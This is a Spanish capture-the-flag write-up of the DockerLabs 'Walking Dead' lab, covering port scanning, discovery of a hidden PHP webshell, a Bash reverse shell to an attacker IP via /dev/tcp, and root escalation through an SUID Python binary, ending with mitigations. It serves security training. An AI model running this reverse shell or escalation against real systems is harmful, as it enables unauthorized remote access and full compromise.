---

title: "Walking Dead"
description: "Write-up de una máquina vulnerable de DockerLabs en la que se obtiene acceso al servidor mediante una webshell y se escalan privilegios utilizando Python."
date: 2026-12-02
author: "Ricardo Ivan Garcia Ramos"
platform: "DockerLabs"
difficulty: "Fácil"
os: "Linux"
category: "Máquina vulnerable"
tags:

- DockerLabs
- Nmap
- Gobuster
- Wfuzz
- Webshell
- Reverse Shell
- Netcat
- Python
- Linux
- Privilege Escalation

---

# Máquina Walking Dead

## Información general

- **Plataforma:** DockerLabs
- **Dificultad:** Fácil
- **Herramientas utilizadas:** Nmap, Gobuster, Wfuzz, cURL, Netcat y GTFOBins.
- **Objetivo:** Obtener acceso al servidor y escalar privilegios hasta conseguir una sesión como `root`.

## 1. Reconocimiento y escaneo de puertos

Como primer paso, realizaremos un escaneo con **Nmap** para identificar los puertos abiertos y los servicios que se encuentran ejecutándose en la máquina.

Utilizaremos el siguiente comando:

```bash
nmap -p- -sCV -T5 -vvv -Pn -oN walking.txt 172.17.0.2
```

**Explicación de los parámetros:**

- `-p-`: escanea todos los puertos TCP (del 1 al 65535).
- `-sC`: ejecuta los scripts predeterminados de Nmap.
- `-sV`: intenta identificar las versiones de los servicios.
- `-T5`: utiliza una velocidad de escaneo muy agresiva.
- `-vvv`: muestra información detallada durante el escaneo.
- `-Pn`: omite el descubrimiento de hosts y trata el objetivo como activo.
- `-oN walking.txt`: guarda los resultados en un archivo de texto.

El resultado del escaneo muestra dos puertos abiertos:

- **Puerto 22:** SSH.
- **Puerto 80:** HTTP.

![Resultado del escaneo de Nmap](./walkingdead/foto1.png)

Al encontrar el puerto 80 abierto, accederemos al servidor web desde el navegador para revisar su contenido.

La página inicial muestra únicamente un mensaje, sin formularios ni elementos visibles con los que podamos interactuar.



Aunque la página parece sencilla, esto no significa que no existan otros recursos disponibles en el servidor. Por ello, continuaremos con la enumeración de directorios.

![Entrando a la pagina objetivo](./walkingdead/foto2.png)

## 2. Enumeración de directorios con Gobuster

Utilizaremos **Gobuster** para realizar fuzzing de directorios y archivos, buscando recursos que no se encuentren enlazados desde la página principal.

Ejecutamos:

```bash
gobuster dir -u http://172.17.0.2/ \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
-x php,html,txt,pdf
```

**Explicación de los parámetros:**

- `dir`: indica que realizaremos enumeración de directorios y archivos.
- `-u`: especifica la URL objetivo.
- `-w`: establece la lista de palabras que se utilizará.
- `-x`: agrega extensiones para buscar archivos con esos formatos.

El resultado muestra dos recursos interesantes:

![Resultado de Gobuster](./walkingdead/foto3.png)

- `backup.txt`: un archivo de texto.
- `hidden`: un directorio que no aparece en la página principal.



Primero accederemos al archivo `backup.txt` para buscar posibles credenciales, rutas o información que nos ayude a continuar.

Sin embargo, su contenido no proporciona información relevante para avanzar.

![Contenido inrrelevante de backup.txt](./walkingdead/foto4.png)

Después, accederemos al directorio `hidden`. Aunque inicialmente no muestra contenido visible, al inspeccionar el código fuente de la página principal encontramos una referencia a un archivo PHP.



Esto nos proporciona una nueva pista. Accederemos al archivo encontrado para comprobar su comportamiento.


![Accediendo a hidden mediante el codigo fuente de la pagina](./walkingdead/foto5.png)

## 3. Descubrimiento de parámetros con Wfuzz

Al entrar al archivo PHP, observamos que la página continúa sin mostrar contenido.

Una página aparentemente vacía todavía puede procesar parámetros enviados mediante una petición HTTP. Por eso, utilizaremos **Wfuzz** para descubrir si existe algún parámetro que permita ejecutar comandos.

Ejecutamos:

```bash
wfuzz -c \
-w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt \
--hw 0 \
-u 'http://172.17.0.2/hidden/.shell.php?FUZZ=id'
```

**Explicación de los parámetros:**

- `-c`: muestra los resultados con colores.
- `-w`: indica el diccionario que se utilizará para probar nombres de parámetros.
- `--hw 0`: filtra las respuestas que contienen cero palabras.
- `-u`: especifica la URL que se analizará.
- `FUZZ`: representa la posición donde Wfuzz probará cada palabra del diccionario.

En este caso, estamos enviando el comando `id` como valor del parámetro que intentamos descubrir.

![Encontrando el parametro](./walkingdead/foto6.png)

Una vez identificado el parámetro, sustituiremos `FUZZ` por `cmd`, manteniendo el comando `id` como valor.

La petición quedaría de la siguiente manera:

```text
http://172.17.0.2/hidden/.shell.php?cmd=id
```

El comando `id` permite conocer el usuario y los grupos con los que se está ejecutando el proceso.



El resultado muestra que los comandos se ejecutan como el usuario **www-data**.

![Resultado obtenido](./walkingdead/foto7.png)

Esto confirma que podemos ejecutar comandos en el servidor a través del parámetro encontrado. Sin embargo, ejecutar comandos desde el navegador resulta limitado, por lo que buscaremos obtener una conexión interactiva mediante una *Reverse Shell*.

## 4. Obtener acceso mediante Reverse Shell

Una Reverse Shell permite que la máquina objetivo inicie una conexión hacia nuestra máquina atacante. De esta manera, podemos interactuar con una terminal del servidor de forma más cómoda.

Para realizar esta conexión utilizaremos un payload de Bash:

```bash
bash -i >& /dev/tcp/192.168.1.154/4444 0>&1
```

En este ejemplo:

- `192.168.1.154`: es la dirección IP de nuestra máquina atacante.
- `4444`: es el puerto que utilizaremos para recibir la conexión.
- `bash -i`: inicia una instancia interactiva de Bash.
- `/dev/tcp/`: permite establecer una conexión TCP desde Bash.

**Importante:** la dirección IP debe corresponder a la interfaz de red desde la que la máquina vulnerable puede alcanzar a nuestra máquina atacante.

### 4.1. Preparar el listener con Netcat

Antes de enviar el payload, abriremos otra terminal en nuestra máquina atacante y dejaremos Netcat escuchando en el puerto 4444:

```bash
sudo nc -nlvp 4444
```

Parámetros:

- `-n`: evita la resolución DNS.
- `-l`: coloca Netcat en modo escucha.
- `-v`: muestra información detallada.
- `-p 4444`: especifica el puerto de escucha.

### 4.2. Enviar el payload

Para enviar el comando a través del parámetro `cmd`, utilizaremos cURL.

El payload contiene caracteres especiales como `&`, `>` y espacios. Si los enviamos directamente en una URL, pueden interpretarse de manera diferente a la esperada.

Por ello, es necesario codificar el contenido para transmitirlo correctamente como parámetro de una petición HTTP.

El parámetro `--data-urlencode` de cURL realiza esta codificación URL. No se trata simplemente de convertir los caracteres a código ASCII, sino de representar los caracteres especiales mediante una codificación válida para una URL.


![Usando cURL para enviar la peticion](./walkingdead/foto8.png)

Una vez enviada la petición, Netcat debería recibir la conexión iniciada por el servidor.





Con la conexión establecida, ya podemos interactuar con el sistema desde nuestra terminal y comenzar la enumeración local para buscar posibles vías de escalada de privilegios.


![Conexion establecida](./walkingdead/foto9.png)

## 5. Enumeración del sistema y escalada de privilegios

Una vez dentro del servidor como `www-data`, el siguiente objetivo será identificar archivos, permisos y binarios que puedan permitirnos obtener mayores privilegios.

En Linux, una técnica habitual de enumeración consiste en buscar binarios con permisos especiales, como SUID. También es importante revisar los programas disponibles en el sistema y sus versiones.


![Enumernado los SUID](./walkingdead/foto10.png)

Durante la enumeración encontramos el binario:

```text
python3.8
```

Este hallazgo es importante porque algunos programas permiten ejecutar comandos con privilegios diferentes a los del usuario actual, dependiendo de sus permisos y de cómo se encuentren configurados.



### 5.1. Abusar de Python mediante GTFOBins

Para investigar si Python puede utilizarse como vía de escalada, consultaremos **GTFOBins**, una recopilación de técnicas que documenta cómo determinados binarios de Unix pueden utilizarse para evadir restricciones o escalar privilegios cuando las condiciones del sistema lo permiten.

En este caso, encontramos una técnica que utiliza Python para ejecutar una shell conservando privilegios.

El comando utilizado es:

```bash
python3.8 -c 'import os; os.execl("/bin/sh", "sh", "-p")'
```

**Explicación del comando:**

- `python3.8`: ejecuta el intérprete de Python.
- `-c`: permite ejecutar código Python directamente desde la terminal.
- `import os`: importa el módulo que permite interactuar con el sistema operativo.
- `os.execl()`: reemplaza el proceso actual por otro programa.
- `"/bin/sh"`: especifica la shell que se ejecutará.
- `"sh"`: establece el nombre del proceso.
- `"-p"`: solicita que la shell conserve los privilegios efectivos en lugar de descartarlos.

Si el binario Python tiene los permisos adecuados para conservar privilegios, este procedimiento permite obtener una shell con mayores permisos.



Finalmente, comprobamos los privilegios de la sesión. El resultado esperado es obtener acceso como **root**, completando así la máquina.

![Privilegios como root](./walkingdead/foto11.png)

## 6. Cadena de ataque

La explotación de esta máquina siguió la siguiente secuencia:

1. **Reconocimiento:** Nmap permitió identificar los puertos 22 y 80.
2. **Enumeración web:** Gobuster encontró el archivo `backup.txt` y el directorio `hidden`.
3. **Descubrimiento de la webshell:** la inspección del código fuente permitió encontrar un archivo PHP.
4. **Descubrimiento del parámetro:** Wfuzz identificó el parámetro `cmd`.
5. **Ejecución remota de comandos:** el comando `id` permitió comprobar que la ejecución se realizaba como `www-data`.
6. **Obtención de acceso interactivo:** se estableció una Reverse Shell mediante Bash y Netcat.
7. **Escalada de privilegios:** se utilizó Python 3.8 para obtener una shell con privilegios de `root`.

## 7. Herramientas utilizadas

| Herramienta | Función                                             |
| ----------- | --------------------------------------------------- |
| Nmap        | Escaneo de puertos y detección de servicios.        |
| Gobuster    | Enumeración de directorios y archivos web.          |
| Wfuzz       | Descubrimiento de parámetros HTTP.                  |
| cURL        | Envío de peticiones HTTP.                           |
| Netcat      | Recepción de la Reverse Shell.                      |
| GTFOBins    | Consulta de técnicas de abuso de binarios Unix.     |
| Python      | Ejecución de la técnica de escalada de privilegios. |

## 8. Vulnerabilidades y técnicas identificadas

- **Exposición de una webshell:** el servidor permite ejecutar comandos mediante un parámetro HTTP.
- **Ejecución remota de comandos (RCE):** la aplicación permite ejecutar comandos del sistema operativo a través de la webshell.
- **Reverse Shell:** se utiliza para obtener una terminal interactiva en la máquina objetivo.
- **Abuso de binarios:** se aprovechan los permisos y características de Python para escalar privilegios.

## 9. ¿Qué aprendí?

Esta máquina permitió practicar diferentes etapas de una auditoría de seguridad:

- La importancia de realizar una enumeración completa antes de intentar explotar un servicio.
- Cómo Gobuster permite encontrar archivos y directorios que no están enlazados en una página web.
- Cómo Wfuzz puede utilizarse para descubrir parámetros HTTP desconocidos.
- Cómo identificar una posible ejecución remota de comandos mediante una webshell.
- Cómo funciona una Reverse Shell y por qué es necesario preparar un listener antes de enviar el payload.
- Cómo utilizar GTFOBins para investigar posibles técnicas de abuso de binarios.
- La importancia de comprobar los permisos efectivos de un proceso antes de considerar exitosa una escalada de privilegios.

## 10. Medidas de mitigación

Desde una perspectiva defensiva, los problemas identificados podrían abordarse mediante las siguientes medidas:

| Problema                         | Medida de mitigación                                                                                          |
| -------------------------------- | ------------------------------------------------------------------------------------------------------------- |
| Webshell expuesta                | Eliminar archivos no autorizados y revisar la integridad del servidor web.                                    |
| Ejecución remota de comandos     | Evitar ejecutar comandos del sistema operativo a partir de parámetros controlados por el usuario.             |
| Acceso del servidor web          | Aplicar el principio de mínimo privilegio al usuario `www-data`.                                              |
| Binarios con permisos especiales | Auditar los permisos SUID y retirar aquellos que no sean necesarios.                                          |
| Escalada mediante Python         | Revisar los permisos del intérprete y evitar configuraciones que permitan conservar privilegios innecesarios. |
| Archivos expuestos               | Restringir el acceso a archivos internos, copias de seguridad y recursos que no deban ser públicos.           |

## 11. Conclusión

La máquina Walking Dead demuestra cómo una aplicación web aparentemente sencilla puede ocultar funcionalidades que permiten comprometer el sistema.

A través de la enumeración de directorios y parámetros fue posible descubrir una webshell, utilizarla para ejecutar comandos y obtener una Reverse Shell. Finalmente, mediante la revisión de los binarios disponibles y el uso de una técnica documentada en GTFOBins, se consiguió escalar privilegios hasta `root`.

La principal lección es que no debemos limitarnos a ejecutar herramientas y copiar comandos: es importante comprender qué información proporciona cada resultado, qué condición permite explotar una vulnerabilidad y cómo podría corregirse desde el punto de vista defensivo.
